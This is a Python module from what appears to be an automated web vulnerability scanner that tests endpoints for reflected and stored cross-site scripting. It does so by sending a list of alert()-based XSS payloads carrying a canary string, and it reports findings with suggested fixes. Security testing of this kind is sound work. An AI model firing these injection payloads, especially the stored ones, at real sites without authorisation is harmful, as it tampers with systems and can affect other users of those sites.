"""
XSS Module

Techniques:
  1. Reflected XSS: inject payloads and check if they appear unescaped in response
  2. Stored XSS: submit payload, then re-fetch the page and check for unescaped output
  3. Context-aware: detect whether injection lands in HTML, attribute, or JS context
"""
import logging
import re
from typing import Optional

import httpx

from core.config import AgentConfig
from core.models import Finding
from core.target import Endpoint, Parameter
from modules.base import BaseModule, ExploitResult
from reasoning.hypotheses import Hypothesis

logger = logging.getLogger(__name__)

# Unique canary to identify exact reflection point
CANARY = "shadowxss7391"

XSS_PAYLOADS = [
    f'<script>alert("{CANARY}")</script>',
    f'"><script>alert("{CANARY}")</script>',
    f"'><script>alert('{CANARY}')</script>",
    f'<img src=x onerror=alert("{CANARY}")>',
    f'<svg onload=alert("{CANARY}")>',
    f'javascript:alert("{CANARY}")',
    f'"><img src=x onerror=alert("{CANARY}")>',
    f"';alert('{CANARY}');//",
]

# Check if payload landed in HTML context unescaped
UNESCAPED_PATTERNS = [
    re.compile(r"<script[^>]*>", re.I),
    re.compile(r"onerror\s*=", re.I),
    re.compile(r"onload\s*=", re.I),
    re.compile(r"<svg[^>]*>", re.I),
    re.compile(r"javascript:", re.I),
]


def _reflected_unescaped(payload: str, response_text: str) -> bool:
    """Check if the payload appears in the response without HTML entity encoding."""
    # Fast path: canary string must be present
    if CANARY not in response_text:
        return False
    # Then check at least one dangerous HTML pattern is also present
    for pattern in UNESCAPED_PATTERNS:
        if pattern.search(response_text):
            return True
    return False


def _infer_injection_context(payload: str, response_text: str) -> str:
    idx = response_text.find(CANARY)
    if idx < 0:
        return "unknown"
    surrounding = response_text[max(0, idx - 30): idx + 30]
    if surrounding.startswith(("\"", "'")):
        return "attribute"
    if "<script" in response_text[max(0, idx - 200): idx]:
        return "script"
    return "html"


class XSSModule(BaseModule):
    MODULE_NAME = "xss"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        param_name = hypothesis.target_parameter

        params_to_test = (
            [p for p in endpoint.parameters if p.name == param_name]
            if param_name else endpoint.parameters
        )

        result = ExploitResult(attempted=1)

        with self._client() as client:
            for parameter in params_to_test:
                finding = self._test_reflected(client, endpoint, parameter)
                if finding:
                    result.finding = finding
                    result.requests_fired = self._requests_fired
                    return result

                finding = self._test_stored(client, endpoint, parameter)
                if finding:
                    result.finding = finding
                    result.requests_fired = self._requests_fired
                    return result

        result.requests_fired = self._requests_fired
        return result

    def _test_reflected(self, client, endpoint: Endpoint, parameter: Parameter) -> Optional[Finding]:
        for payload in XSS_PAYLOADS:
            url = endpoint.with_param(parameter.name, payload) if parameter.location == "query" else endpoint.url

            if parameter.location == "body" and endpoint.method == "POST":
                resp = self._request(client, "POST", endpoint.url,
                                     data={parameter.name: payload})
            else:
                resp = self._request(client, endpoint.method, url)

            if not resp:
                continue

            if _reflected_unescaped(payload, resp.text):
                context = _infer_injection_context(payload, resp.text)
                return Finding(
                    vuln_type="xss",
                    title=f"Reflected XSS in `{parameter.name}` ({context} context)",
                    endpoint=endpoint.url,
                    http_method=endpoint.method,
                    parameter=parameter.name,
                    payload=payload,
                    evidence=self._extract_context(resp.text, CANARY),
                    description=(
                        f"The parameter `{parameter.name}` reflects user-supplied input "
                        f"into the HTML response without proper encoding. An attacker can "
                        f"inject arbitrary JavaScript that executes in the victim's browser "
                        f"(injection context: {context})."
                    ),
                    suggested_fix=(
                        f"HTML-encode all user input before rendering. Use your framework's "
                        f"template auto-escaping. For `{context}` context, ensure "
                        + ("attribute values are quoted and the value is HTML-encoded."
                           if context == "attribute" else
                           "the value passes through htmlspecialchars() or equivalent.")
                    ),
                    confidence=0.93,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
                )
        return None

    def _test_stored(self, client, endpoint: Endpoint, parameter: Parameter) -> Optional[Finding]:
        """Submit XSS payload, then re-fetch the page and check for stored reflection."""
        if endpoint.method not in ("POST", "PUT", "PATCH"):
            return None

        payload = XSS_PAYLOADS[0]
        if parameter.location == "body":
            resp = self._request(client, endpoint.method, endpoint.url,
                                 data={parameter.name: payload})
        else:
            url = endpoint.with_param(parameter.name, payload)
            resp = self._request(client, endpoint.method, url)

        if not resp:
            return None

        # Re-fetch the same page (or a likely display page)
        get_url = endpoint.url.replace("/create", "").replace("/add", "")
        check_resp = self._request(client, "GET", get_url)
        if not check_resp:
            return None

        if _reflected_unescaped(payload, check_resp.text):
            return Finding(
                vuln_type="xss",
                title=f"Stored XSS via `{parameter.name}`",
                endpoint=endpoint.url,
                http_method=endpoint.method,
                parameter=parameter.name,
                payload=payload,
                evidence=self._extract_context(check_resp.text, CANARY),
                description=(
                    f"A payload submitted to `{endpoint.method} {endpoint.path}` via `{parameter.name}` "
                    f"was stored and subsequently served unescaped from `{get_url}`. "
                    f"This allows persistent XSS that affects every user who views the page."
                ),
                suggested_fix=(
                    "Sanitize and HTML-encode stored content at the point of retrieval. "
                    "Consider a Content Security Policy (CSP) as defense-in-depth."
                ),
                confidence=0.90,
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:L/A:N",
            )
        return None

    def _extract_context(self, html: str, marker: str) -> str:
        idx = html.find(marker)
        if idx < 0:
            return html[:300]
        start = max(0, idx - 150)
        end = min(len(html), idx + 150)
        return f"...{html[start:end]}..."
